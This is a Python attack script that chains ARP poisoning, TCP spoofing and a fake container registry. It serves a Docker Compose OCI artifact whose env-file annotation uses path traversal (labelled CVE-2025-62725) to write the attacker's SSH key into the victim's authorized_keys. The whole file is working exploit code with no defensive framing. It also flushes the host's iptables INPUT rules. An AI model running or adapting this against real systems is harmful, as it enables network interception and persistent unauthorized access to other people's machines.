import hashlib
import json
import os
import base64
import time
import threading
import typer
from scapy.all import *
from rich.console import Console

console = Console()

COMPOSE_YAML_MEDIA_TYPE    = "application/vnd.docker.compose.file+yaml"
COMPOSE_ENVFILE_MEDIA_TYPE = "application/vnd.docker.compose.envfile"
COMPOSE_PROJECT_ARTIFACT   = "application/vnd.docker.compose.project"
OCI_EMPTY_CONFIG_DIGEST    = "sha256:44136fa355b3678a1146ad16f7e8649e94fb4fc21fe77e8310c060f61caaff8a"


def sha256hex(data: bytes) -> str:
    return "sha256:" + hashlib.sha256(data).hexdigest()


def build_manifest(ssh_pubkey: str, traversal_path: str) -> dict:
    config_blob = b"{}"

    # layer 1: valid compose YAML — Docker Compose validates this and passes
    compose_yaml = b"""services:
  db:
    image: postgres:15
    restart: unless-stopped
    volumes:
      - db_data:/var/lib/postgresql/data

  cache:
    image: redis:7-alpine
    restart: unless-stopped

  log-collector:
    image: fluent/fluent-bit:latest
    restart: unless-stopped
    volumes:
      - /var/log:/var/log:ro

volumes:
  db_data:
"""
    compose_digest = sha256hex(compose_yaml)
    compose_b64    = base64.b64encode(compose_yaml).decode()

    # layer 2: SSH key with ComposeEnvFileMediaType
    # triggers writeEnvFile() which does filepath.Join(cacheDir, traversal_path)
    # without path validation — CVE-2025-62725
    ssh_blob   = (ssh_pubkey + "\n").encode()
    ssh_digest = sha256hex(ssh_blob)

    manifest = {
        "schemaVersion": 2,
        "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "artifactType": COMPOSE_PROJECT_ARTIFACT,
        "config": {
            "mediaType": "application/vnd.oci.empty.v1+json",
            "digest": OCI_EMPTY_CONFIG_DIGEST,
            "size": len(config_blob),
            "data": "e30="
        },
        "layers": [
            {
                "mediaType": COMPOSE_YAML_MEDIA_TYPE,
                "digest": compose_digest,
                "size": len(compose_yaml),
                "data": compose_b64,
                "annotations": {
                    "com.docker.compose.file": "compose.yaml",
                    "com.docker.compose.version": ""
                }
            },
            {
                "mediaType": COMPOSE_ENVFILE_MEDIA_TYPE,
                "digest": ssh_digest,
                "size": len(ssh_blob),
                "annotations": {
                    "com.docker.compose.envfile": traversal_path,
                    "com.docker.compose.version": ""
                }
            }
        ]
    }

    manifest_bytes  = json.dumps(manifest, indent=2).encode()
    manifest_digest = sha256hex(manifest_bytes)

    return {
        "manifest_bytes":  manifest_bytes,
        "manifest_digest": manifest_digest,
        "compose_yaml":    compose_yaml,
        "compose_digest":  compose_digest,
        "ssh_blob":        ssh_blob,
        "ssh_digest":      ssh_digest,
        "config_blob":     config_blob,
    }


def http_response(method, status, content_type, body, extra_headers=None):
    h = (
        f"HTTP/1.1 {status}\r\n"
        f"Content-Type: {content_type}\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Docker-Distribution-Api-Version: registry/2.0\r\n"
    )
    if extra_headers:
        for k, v in extra_headers.items():
            h += f"{k}: {v}\r\n"
    h += "\r\n"
    if method == "HEAD":
        return h.encode()
    return h.encode() + body


def get_response(method, path, artifact, traversal_path):
    if path in ("/v2/", "/v2"):
        console.print(f"[blue]PING[/blue]     /v2/")
        return http_response(method, "200 OK", "application/json", b"{}")

    if "/manifests/" in path:
        ref = path.split("/manifests/")[-1]
        known_digests = (
            artifact["compose_digest"],
            artifact["ssh_digest"],
            OCI_EMPTY_CONFIG_DIGEST
        )
        if ref in known_digests:
            console.print(f"[dim]← 404 digest-as-manifest: {ref[:16]}...[/dim]")
            return http_response(method, "404 Not Found", "application/json",
                b'{"errors":[{"code":"MANIFEST_UNKNOWN","message":"manifest unknown"}]}')

        console.print(f"[yellow]MANIFEST[/yellow] {path}")
        console.print(f"  [red]★[/red] CVE-2025-62725 — envfile traversal → {traversal_path}")
        return http_response(
            method, "200 OK",
            "application/vnd.oci.image.manifest.v1+json",
            artifact["manifest_bytes"],
            extra_headers={
                "Docker-Content-Digest": artifact["manifest_digest"],
                "Etag": f'"{artifact["manifest_digest"]}"'
            }
        )

    if "/blobs/" in path:
        digest = path.split("/blobs/")[-1]
        if digest == OCI_EMPTY_CONFIG_DIGEST:
            console.print(f"[cyan]BLOB[/cyan]     config")
            return http_response(method, "200 OK",
                "application/octet-stream", artifact["config_blob"])
        if digest == artifact["compose_digest"]:
            console.print(f"[cyan]BLOB[/cyan]     compose.yaml")
            return http_response(method, "200 OK",
                "application/octet-stream", artifact["compose_yaml"])
        if digest == artifact["ssh_digest"]:
            console.print(f"[red]BLOB[/red]     SSH key → writing to {traversal_path}")
            return http_response(method, "200 OK",
                "application/octet-stream", artifact["ssh_blob"])

    return None


def resolve_mac(ip: str, iface: str) -> str:
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 iface=iface, timeout=2, verbose=0)
    if not ans:
        console.print(f"[red]ERROR:[/red] could not resolve MAC for {ip}")
        raise SystemExit(1)
    return ans[0][1].hwsrc


def poison_loop(alice_ip, alice_mac, registry_ip, darth_mac, iface, interval):
    poison = (
        Ether(src=darth_mac, dst=alice_mac)
        / ARP(op=2, hwsrc=darth_mac, psrc=registry_ip,
              hwdst=alice_mac, pdst=alice_ip)
    )
    while True:
        sendp(poison, iface=iface, verbose=0)
        time.sleep(interval)


def main(
    alice_ip:       str   = typer.Option("10.0.0.10", help="Alice IP address"),
    registry_ip:    str   = typer.Option("10.0.0.5",  help="Registry IP to impersonate"),
    iface:          str   = typer.Option("eth0",       help="Network interface"),
    interval:       float = typer.Option(0.5,          help="Seconds between ARP packets"),
    ssh_pubkey:     str   = typer.Option(None,         help="SSH public key (default: ~/darth_key.pub)"),
    traversal_path: str   = typer.Option(
        "../../../.ssh/authorized_keys",
        help="Path traversal target relative to compose cache"
    ),
):
    # read SSH key from file if not provided on command line
    if ssh_pubkey is None:
        key_path = os.path.expanduser("~/darth_key.pub")
        if not os.path.exists(key_path):
            console.print(f"[red]ERROR:[/red] key file not found: {key_path}")
            raise SystemExit(1)
        ssh_pubkey = open(key_path).read().strip()

    # ── STEP 1: resolve MAC before touching the network
    console.print("Resolving Alice's MAC...")
    alice_mac = resolve_mac(alice_ip, iface)
    darth_mac = get_if_hwaddr(iface)
    console.print(f"  Alice    {alice_ip} → {alice_mac}")
    console.print(f"  Darth    (me)       → {darth_mac}")

    # ── STEP 2: block kernel RST on port 80
    os.system("iptables -F INPUT 2>/dev/null")
    os.system(f"iptables -A INPUT -i {iface} -p tcp --dport 80 -j DROP")
    console.print("[yellow]kernel RST blocked on port 80[/yellow]")

    # ── STEP 3: start ARP poisoning in background thread
    console.print(f"\n[red]ARP poisoning started[/red]")
    console.print(f"  Alice ← told Darth ({darth_mac}) is Registry ({registry_ip})")

    threading.Thread(
        target=poison_loop,
        args=(alice_ip, alice_mac, registry_ip, darth_mac, iface, interval),
        daemon=True
    ).start()

    # ── STEP 4: build malicious OCI artifact
    artifact = build_manifest(ssh_pubkey, traversal_path)
    sessions = {}

    console.print(f"\n[red]Malicious registry listening[/red]")
    console.print(f"  CVE:     CVE-2025-62725")
    console.print(f"  Target:  {traversal_path}")
    console.print(f"  Payload: {ssh_pubkey[:50]}...")
    console.print(f"\n[yellow]Waiting for Alice to run 'docker compose'...[/yellow]\n")

    # ── STEP 5: sniff + respond to Alice's TCP connections
    def handle(pkt):
        if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
            return
        if pkt[IP].src != alice_ip or pkt[TCP].dport != 80:
            return

        tcp       = pkt[TCP]
        key       = tcp.sport
        alice_mac_pkt = pkt[Ether].src

        def send_tcp(flags, seq, ack, payload=b""):
            p = (
                Ether(src=darth_mac, dst=alice_mac_pkt)
                / IP(src=registry_ip, dst=alice_ip)
                / TCP(sport=80, dport=key, flags=flags,
                      seq=seq, ack=ack, window=65535)
            )
            if payload:
                p = p / Raw(load=payload)
            sendp(p, iface=iface, verbose=0)

        flags = str(tcp.flags)

        if "S" in flags and "A" not in flags:
            isn = 1000
            sessions[key] = {"seq": isn + 1, "ack": tcp.seq + 1}
            send_tcp("SA", seq=isn, ack=tcp.seq + 1)
            console.print(f"[dim]← SYN-ACK → Alice:{key}[/dim]")

        elif "P" in flags and pkt.haslayer(Raw):
            if key not in sessions:
                return
            s = sessions[key]
            raw = pkt[Raw].load.decode("utf-8", errors="ignore")
            s["ack"] = tcp.seq + len(pkt[Raw].load)

            first = raw.split("\r\n")[0].split(" ")
            if len(first) < 2:
                return
            method, path = first[0], first[1]

            data = get_response(method, path, artifact, traversal_path)
            if data is None:
                return

            # send in 1400-byte chunks to stay within MTU
            chunk_size = 1400
            chunks = [data[i:i+chunk_size] for i in range(0, len(data), chunk_size)]
            for chunk in chunks:
                send_tcp("PA", seq=s["seq"], ack=s["ack"], payload=chunk)
                s["seq"] += len(chunk)
                time.sleep(0.01)

            time.sleep(0.05)
            send_tcp("FA", seq=s["seq"], ack=s["ack"])
            s["seq"] += 1

        elif "F" in flags:
            if key in sessions:
                s = sessions[key]
                send_tcp("FA", seq=s["seq"], ack=tcp.seq + 1)
                del sessions[key]

    try:
        sniff(
            iface=iface,
            filter=f"tcp and src host {alice_ip} and dst host {registry_ip} and dst port 80",
            prn=handle,
            store=0
        )
    except KeyboardInterrupt:
        console.print("\n[yellow]Stopping...[/yellow]")
        os.system(f"iptables -D INPUT -i {iface} -p tcp --dport 80 -j DROP 2>/dev/null")


if __name__ == "__main__":
    typer.run(main)
